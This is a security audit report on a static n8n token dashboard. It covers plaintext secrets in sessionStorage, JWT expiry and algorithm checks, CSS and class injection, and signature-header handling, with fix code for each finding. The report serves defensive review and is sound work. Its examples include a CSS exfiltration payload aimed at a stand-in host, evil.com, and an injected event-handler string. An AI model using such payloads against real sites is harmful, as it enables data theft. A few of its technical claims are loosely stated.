# Security Audit Report
## n8n Token Dashboard v4
**Audited by:** Senior Security Engineer Review  
**File:** `n8n-token-dashboard-v4.html`  
**Scope:** Full static single-file frontend — XSS, injection, auth, data handling, CSP, crypto, secrets, DoS surface  
**Severity Scale:** 🔴 CRITICAL · 🟠 HIGH · 🟡 MEDIUM · 🔵 LOW · ✅ PASS

---

## EXECUTIVE SUMMARY

The codebase demonstrates **above-average security awareness** for a frontend-only dashboard. A deliberate `Sanitize` module exists, Authorization headers are used correctly, and several modern defenses (AbortController, HMAC signature verification, rate limiting) are in place. However, **7 real vulnerabilities** were found across authentication, cryptography, data handling, and client-side storage — two of which are HIGH severity.

| Category | Findings |
|---|---|
| 🔴 Critical | 0 |
| 🟠 High | 2 |
| 🟡 Medium | 3 |
| 🔵 Low | 2 |
| ✅ Pass | 14 |

---

## 🟠 HIGH — FINDING 1: Secrets Persisted Plaintext in sessionStorage

**Location:** `Config.save()` → line 666  
**Code:**
```js
sessionStorage.setItem('n8n_cfg_v4', JSON.stringify(_c));
```
**The problem:**  
`jwtSecret`, `apiKey`, `jwtToken`, and `sigSecret` are all serialized into a single JSON blob and written to `sessionStorage` in **plaintext**. This means:

- Any JavaScript running on the same origin (e.g. a browser extension, an injected ad script, or an XSS payload elsewhere on the host) can call `sessionStorage.getItem('n8n_cfg_v4')` and read every secret in one call.
- DevTools → Application tab exposes all secrets to anyone with physical or remote access to the browser.
- `sessionStorage` is accessible to all scripts on the page — the IIFE wrapper does not protect it.

**Impact:** Full credential theft — HMAC signing secret, bearer token, and JWT secret exposed.

**Fix:**
```js
// Separate sensitive from non-sensitive config
const SENSITIVE_KEYS = ['apiKey','jwtSecret','jwtToken','sigSecret'];

function save(u) {
  _c = {..._c, ...u};
  // Store non-sensitive config only
  const safe = Object.fromEntries(
    Object.entries(_c).filter(([k]) => !SENSITIVE_KEYS.includes(k))
  );
  sessionStorage.setItem('n8n_cfg_v4', JSON.stringify(safe));
  // Sensitive fields stay in memory (_c) only — never persisted
}
```
Secrets should live only in the in-memory `_c` object and be re-entered each session. If persistence is required, use the Web Crypto API to encrypt them under a user-supplied passphrase before storage.

---

## 🟠 HIGH — FINDING 2: JWT Algorithm Confusion — `alg: none` Not Rejected on Decode

**Location:** `JWT.decode()` → line 689, `JWT.isExpired()` → line 690  
**Code:**
```js
function decode(token){
  try{
    const p=String(token||'').split('.');
    if(p.length!==3)return null;
    return{header:JSON.parse(b64uDec(p[0])),payload:JSON.parse(b64uDec(p[1]))};
  }catch(e){return null;}
}
function isExpired(token){
  const d=decode(token);
  if(!d||!d.payload.exp)return false; // ← returns false (not expired) if exp is missing
  return Date.now()/1000>d.payload.exp;
}
```
**The problem:**  
The `decode` function does **not validate the `alg` header**. If a user pastes a token with `alg: none` (a known JWT attack vector), it will decode and pass `isExpired()` unchallenged. Additionally, `isExpired()` returns `false` — meaning "not expired / valid" — when `d.payload.exp` is absent. An attacker crafting a token with no `exp` claim will always appear valid to this check.

**Impact:** A maliciously crafted JWT pasted into the manual field, or injected via a compromised config restoration, could bypass expiry validation and be sent as a Bearer token to n8n.

**Fix:**
```js
const ALLOWED_ALGS = ['HS256', 'HS384', 'HS512'];

function decode(token) {
  try {
    const p = String(token||'').split('.');
    if(p.length !== 3) return null;
    const header = JSON.parse(b64uDec(p[0]));
    // Reject alg:none and unsupported algorithms
    if(!ALLOWED_ALGS.includes(header.alg)) return null;
    return { header, payload: JSON.parse(b64uDec(p[1])) };
  } catch(e) { return null; }
}

function isExpired(token) {
  const d = decode(token);
  if(!d) return true;
  if(!d.payload.exp) return true; // no exp = treat as expired, not valid
  return Date.now()/1000 > d.payload.exp;
}
```

---

## 🟡 MEDIUM — FINDING 3: CSS Injection via Unvalidated `style` Attribute Writes

**Location:** `updateLifecycle()` → lines 737–738, `R.daily()` → line 1042  
**Code:**
```js
fill.style.width = pct.toFixed(1) + '%';
fill.style.background = pct < (...) ? 'linear-gradient(...)' : '...';
// and in daily():
`<div class="bar-fill" style="width:${pct}%"></div>`
```
**The problem:**  
`pct` is derived from `JWT.lifetimePct()` which calls `Date.now()` — safe. However, in `R.daily()`, `pct` is computed as:
```js
const pct = (Sanitize.num(x.tokens, 0) / mx * 100).toFixed(1);
```
`Sanitize.num` returns a float, `toFixed(1)` returns a string. That string is interpolated directly into a `style="width:${pct}%"` attribute inside an `innerHTML` assignment. While `Sanitize.num` prevents numeric injection here, the pattern is fragile — a future developer adding a different `pct`-like variable sourced from API data could trivially introduce CSS injection (`); background:url(https://evil.com/exfil?` style payloads), which bypasses HTML entity escaping entirely because it's inside a `style` attribute, not an HTML text node.

**Impact:** CSS injection enabling UI redressing, data exfiltration via `background-image: url()`, or clickjacking overlay.

**Fix:**
```js
// Clamp and validate before ANY style interpolation
const pct = Math.min(100, Math.max(0, parseFloat(x.tokens) / mx * 100));
// Use a numeric check, never string interpolation from API data into style attrs
el.style.width = pct.toFixed(1) + '%'; // DOM property assignment — safe
```
**Rule:** Always set `element.style.property = value` via DOM property assignment rather than string-interpolating into `innerHTML style="..."`. DOM property assignment cannot carry injection payloads.

---

## 🟡 MEDIUM — FINDING 4: Toast Class Injection

**Location:** `toast()` → line 1141  
**Code:**
```js
function toast(msg, type) {
  const t = document.createElement('div');
  t.className = `toast toast-${type||'success'}`;  // ← type not validated
  t.textContent = String(msg).slice(0,120);
```
**The problem:**  
`type` is passed in by callers throughout the codebase as string literals like `'success'`, `'error'`, `'warn'`. However, `type` is **not validated against an allowlist** before being interpolated into `className`. If any future code path passes user-controlled data as `type` (e.g. from an API error response field), an attacker could inject arbitrary CSS class names or whitespace-separated classes.

Example attack: `toast(msg, 'success" onmouseover="evil()')` — while className does not execute JS directly, injected class names can be used to break layout, leak information via CSS selectors, or abuse any CSS rules matching attacker-controlled class names.

**Fix:**
```js
const VALID_TOAST_TYPES = new Set(['success','error','warn','info','purple']);
function toast(msg, type) {
  const safeType = VALID_TOAST_TYPES.has(type) ? type : 'info';
  const t = document.createElement('div');
  t.className = `toast toast-${safeType}`;
  t.textContent = String(msg).slice(0, 120);
  ...
}
```

---

## 🟡 MEDIUM — FINDING 5: Signature Verification Skips Silently on Missing Header

**Location:** `SigVerifier.verify()` → lines 642–643, and caller at line 971–975  
**Code:**
```js
async function verify(body, sigHeader, secret) {
  if(!secret) return {skipped:true};
  if(!sigHeader) return {ok:false, msg:'No signature header in response'};
  ...
}
// Caller:
const vr = await SigVerifier.verify(rawText, sigVal, cfg.sigSecret);
if(!vr.skipped && !vr.ok) throw new Error(`Signature verification failed: ${vr.msg}`);
if(vr.ok) toast('✓ Signature verified','success');
```
**The problem:**  
When `sigSecret` is configured but `sigHeader` is absent from the response, `verify()` returns `{ok:false}` which **correctly throws an error** — good. But there's a silent gap: the condition `!vr.skipped && !vr.ok` means a `{skipped:true}` result (no secret configured) passes completely silently with no user indication. More critically, if an n8n misconfiguration causes the signature header to be stripped by a reverse proxy, the verification fails with a rejection error — but the error message `'No signature header in response'` does not distinguish between "proxy stripped it" and "n8n never sent it", making debugging misleading and potentially causing operators to disable signature checking to resolve what appears to be an n8n config problem.

There is also a subtle issue: `sigHeader` is read from `resp.headers.get(cfg.sigHeader)` — `cfg.sigHeader` is user-input (maxlength 64, stored in sessionStorage). A user could set it to a header name that happens to always be present (like `Content-Type`), causing the HMAC to be computed against the wrong value and always failing, or against a predictable value and always passing with a known hash.

**Fix:**
```js
// Validate sigHeader name against an allowlist
const ALLOWED_SIG_HEADERS = [
  'x-hub-signature-256', 'x-signature-256', 
  'x-webhook-signature', 'x-hmac-signature'
];
// In Config.save():
sigHeader: ALLOWED_SIG_HEADERS.includes(
  document.getElementById('inSigHeader').value.trim().toLowerCase()
) ? document.getElementById('inSigHeader').value.trim().toLowerCase() 
  : 'x-hub-signature-256',
```

---

## 🔵 LOW — FINDING 6: `b64uDec` Uses `atob` — Vulnerable to Non-ASCII Payloads

**Location:** `JWT.b64uDec()` → line 676  
**Code:**
```js
function b64uDec(s){
  s=s.replace(/-/g,'+').replace(/_/g,'/');
  while(s.length%4)s+='=';
  return atob(s); // returns a binary string, not UTF-8
}
```
**The problem:**  
`atob()` returns a Latin-1 binary string, not Unicode. When `JSON.parse()` is called on it, multi-byte UTF-8 sequences in JWT claims (e.g. a `sub` claim containing Chinese characters or emoji) will be mis-decoded or throw a `SyntaxError`. The `try/catch` in `decode()` catches this silently and returns `null`, which propagates as "no token" or "not expired" in some code paths. An attacker could craft a JWT with a UTF-8 payload that decodes to `null` through this path, potentially bypassing validation.

**Fix:**
```js
function b64uDec(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while(s.length % 4) s += '=';
  // Correct UTF-8 decoding
  const binary = atob(s);
  const bytes = Uint8Array.from(binary, c => c.charCodeAt(0));
  return new TextDecoder('utf-8', {fatal: true}).decode(bytes);
}
```
`{fatal: true}` causes `TextDecoder` to throw on invalid byte sequences rather than silently substituting replacement characters, which keeps the `try/catch` in `decode()` working correctly.

---

## 🔵 LOW — FINDING 7: Rate Limiter Bypassable by Page Refresh

**Location:** `RateLimit` module → lines 573–633  
**The problem:**  
The rate limit state (`_calls`, `_blocked`, `_backoffLevel`) is stored entirely in JavaScript memory within the IIFE closure. Refreshing the page or opening a second tab resets the counters to zero completely, allowing an unlimited number of fetches. The exponential backoff is similarly reset. For a monitoring dashboard this is an accepted tradeoff, but it means the rate limiter provides UI friction only — not actual abuse prevention.

**Fix (if abuse prevention is needed):**
```js
// Persist call timestamps across page loads
function _loadCalls() {
  try {
    const stored = sessionStorage.getItem('n8n_rl_calls');
    return stored ? JSON.parse(stored).filter(t => Date.now()-t < WINDOW_MS) : [];
  } catch(e) { return []; }
}
function _saveCalls() {
  sessionStorage.setItem('n8n_rl_calls', JSON.stringify(_calls));
}
// Call _saveCalls() after every record()
```
Note: True server-side rate limiting on the n8n webhook is the correct long-term fix for abuse prevention.

---

## ✅ PASSING CONTROLS (14)

| # | Control | Evidence |
|---|---|---|
| 1 | **SQL Injection** | Not applicable — no database calls. All data stays in memory. |
| 2 | **XSS — innerHTML sinks** | `Sanitize.html()` applied to all API-derived strings before `innerHTML` insertion |
| 3 | **XSS — toast messages** | `textContent` used, not `innerHTML` — immune to markup injection |
| 4 | **Authorization header** | Bearer token always sent in `Authorization` header; URL is validated to not contain credentials |
| 5 | **HTTPS enforcement** | `Sanitize.url()` rejects non-HTTPS URLs at both input validation and fetch time |
| 6 | **Webhook signature** | HMAC-SHA256 response verification implemented with near-constant-time comparison |
| 7 | **Request timeout** | `AbortController` enforces 15s hard timeout on all fetch calls |
| 8 | **Input length limits** | `maxlength` on all inputs; `.slice()` enforced server-side in `Config.save()` |
| 9 | **Numeric field safety** | All API numeric fields passed through `Sanitize.int()` / `Sanitize.num()` / `Sanitize.cost()` with explicit clamping |
| 10 | **Timestamp safety** | `Sanitize.ts()` validates parse result, rejects far-future timestamps |
| 11 | **Model name safety** | `Sanitize.model()` strips non-allowlisted characters, caps at 80 chars |
| 12 | **Content Security Policy** | `default-src 'none'` base with minimal allowlisted sources |
| 13 | **Referrer policy** | `no-referrer` set — prevents URL leakage to third-party resources |
| 14 | **Response size cap** | `usage.slice(0,10000)` prevents processing unbounded API responses |

---

## REMEDIATION PRIORITY

| Priority | Finding | Effort |
|---|---|---|
| 🟠 Fix first | Secrets in sessionStorage plaintext | Medium — split config, keep secrets in memory only |
| 🟠 Fix first | JWT `alg:none` + missing `exp` bypass | Low — 6-line allowlist + invert the `exp` null check |
| 🟡 Fix next | CSS injection pattern in style attrs | Low — switch to `el.style.prop = val` DOM assignment |
| 🟡 Fix next | Toast class injection | Low — add 5-line allowlist Set |
| 🟡 Fix next | Signature header allowlist | Low — add allowlist array, validate on save |
| 🔵 Optional | `atob` UTF-8 decoding | Low — swap to TextDecoder |
| 🔵 Optional | Rate limiter persistence | Low — sessionStorage persist timestamps |

---

## ARCHITECTURAL NOTE FOR PRODUCTION

This is a **single-file static HTML app** — there is a hard ceiling on what client-side security can achieve. The following risks are **inherent to the architecture** and cannot be fixed in this file:

1. **Secret exposure via DevTools** — Any secret in browser memory can be read by the user or by malicious extensions. For production use, secrets should be managed by a backend proxy that holds credentials and the dashboard calls the proxy, not n8n directly.

2. **No server-side rate limiting** — Configure n8n's webhook to rate-limit by IP. The n8n Cloud plan includes this; self-hosted users should place nginx/Cloudflare in front.

3. **JWT signing in-browser** — The HMAC secret used to sign JWTs is exposed in JavaScript memory. In a real auth system, JWTs are signed server-side and the secret never reaches the client. Consider this a development/monitoring convenience, not production-grade auth.
